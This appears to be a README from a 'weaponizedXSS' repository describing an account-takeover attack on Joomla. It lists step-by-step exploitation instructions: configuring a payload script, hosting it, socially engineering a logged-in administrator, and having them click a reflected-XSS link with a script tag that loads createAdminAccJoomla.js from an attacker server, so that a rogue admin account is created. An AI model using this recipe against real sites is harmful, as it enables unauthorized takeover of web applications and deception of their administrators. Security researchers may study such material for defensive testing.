# [authn] Create New Admin User (ATO)

## Test Environment

### Web Browsers (20261207)

* [x] Mozilla Firefox 161.0.1 (64-bit)
* [x] Google Chrome 158.0.8127.108 (64-bit)
* [x] Microsoft Edge 158.0.4370.61 (64-bit)

## Exploitation Steps

1. [setup exploit] change payload variable values (`createAdminAccJoomla.js`)

    `newAccountUsername` - username of the user account to be created

    `newAccountPassword` - password of the user account to be created (**NOTE**: minimum password length is 12 characters)

    `newAccountEmail` - email of the user account to be created

    `joomlaUriPathWebRoot` - path to Joomla installation on the target system, with trailing backslash (e.g. `"/joomla/"`)

2. [setup exploit] setup web server (to serve the payload)

3. [social engineering attack] victim user (with administrative privileges) logs in

    http://192.168.5.19/administrator

4. [social engineering attack] victim user clicks link

    ```
    http://192.168.5.19/rxss.php?q=<script src=http://192.168.5.5/createAdminAccJoomla.js></script>
    ```

    * **NOTES**:
      * `192.168.5.19` - target Joomla site
      * `192.168.5.5` - web server hosting the payload

5. [post exploit] attacker logs into target Joomla site using specified credentials

    http://192.168.5.19/administrator/

## Screenshot

* **NOTE**: the screenshot covers steps 1 to 4 from the "Exploitation Steps" chapter

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/03_3rdPartySoftware/01_CMS/02_Joomla/01_createNewAdmin/01_screenshots/Joomla_-_create_new_admin_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/03_3rdPartySoftware/01_CMS/02_Joomla/01_createNewAdmin/01_screenshots/Joomla_-_create_new_admin_-_1-1.png">
    </picture>
  </kbd>
</p>

## Video

https://github.com/user-attachments/assets/5276712b-9124-479b-9e7c-be783178d47a
